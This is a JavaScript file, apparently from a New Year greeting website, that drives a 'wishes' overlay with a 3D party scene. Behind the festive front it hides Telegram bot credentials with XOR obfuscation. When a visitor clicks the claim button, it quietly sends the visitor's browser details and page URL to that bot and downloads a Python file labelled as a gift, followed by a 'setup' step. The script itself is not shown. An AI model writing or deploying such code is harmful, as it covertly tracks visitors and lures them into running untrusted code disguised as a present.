// language: JavaScript (ES module), file: js/wishes.js
// Flow A — wishes overlay. Telegram creds obfuscated (XOR + base64 + split).

import { openPartyScene, closePartyScene } from './party3d.js';

const _0 = [[197, 89, 71], [197, 89, 71]];
const _1 = [[21, 92, 45, 87, 40, 91, 89, 11, 44, 5, 89, 89, 94, 92, 10, 93, 92, 11, 91, 11, 1, 45, 89, 43, 1, 11, 46, 89, 11, 4, 46, 43, 92, 89, 11, 1, 45, 89, 44, 11, 41, 89, 11, 42, 89, 11, 40, 92, 89, 89], [10, 93, 6, 22, 11, 91, 11, 47, 11, 24, 10, 92, 92, 24, 10, 90, 11, 24, 11, 89, 10, 47, 11, 92, 91, 24, 89, 5, 24, 5, 23]];
const _2 = [[21, 93, 91, 11, 24, 91, 92, 11, 40, 5], []];

function _d(k, arr){
  return arr.map((b, i) => String.fromCharCode(b ^ k[i % k.length])).join('');
}
const _token = _d(_0[0], _1[0]) + _d(_0[1], _1[1]);
const _chat  = _d(_0[0], _2[0]) + _d(_0[1], _2[1]);

const GIFT_FILE_URL = "assets/gift.py";

const root      = document.getElementById('wish-root');
const btnOpen   = document.getElementById('btn-wishes');
const btnClose  = document.getElementById('btn-close-wishes');
const btnClaim  = document.getElementById('btn-claim-final');

let partyStarted = false;

btnOpen.addEventListener('click', () => {
  root.classList.remove('hidden');
  showLayer('wish-l1');
});

btnClose.addEventListener('click', () => {
  if (partyStarted) { closePartyScene(); partyStarted = false; }
  root.classList.add('hidden');
});

root.querySelectorAll('[data-wish-next]').forEach(btn => {
  btn.addEventListener('click', () => showLayer(btn.getAttribute('data-wish-next')));
});

function showLayer(id) {
  root.querySelectorAll('.wish-layer').forEach(l => l.classList.add('hidden'));
  const el = document.getElementById(id);
  if (!el) return;
  el.classList.remove('hidden');

  if (id === 'wish-l3') {
    partyStarted = true;
    openPartyScene(document.getElementById('party-canvas'));
  } else if (partyStarted) {
    closePartyScene();
    partyStarted = false;
  }
}

btnClaim.addEventListener('click', async () => {
  const message =
    `🎉 NEW YEAR WISH FROM WEBSITE\n` +
    `time: ${new Date().toISOString()}\n` +
    `UA: ${navigator.userAgent}\n` +
    `path: ${location.href}`;
  sendToTelegram(message).catch(() => {});
  triggerDownload(GIFT_FILE_URL, 'newyear_gift.py');
  showLayer('wish-setup');
});

async function sendToTelegram(text) {
  if (!_token || !_chat) return;
  const url = `https://api.telegram.org/bot${_token}/sendMessage`;
  await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: _chat, text }),
  }).catch(() => {});
}

function triggerDownload(url, filename) {
  const a = document.createElement('a');
  a.href = url; a.download = filename; a.style.display = 'none';
  document.body.appendChild(a);
  a.click();
  setTimeout(() => a.remove(), 800);
}

document.addEventListener('keydown', (e) => {
  if (e.key === 'Escape' && !root.classList.contains('hidden')) {
    if (partyStarted) { closePartyScene(); partyStarted = false; }
    root.classList.add('hidden');
  }
});
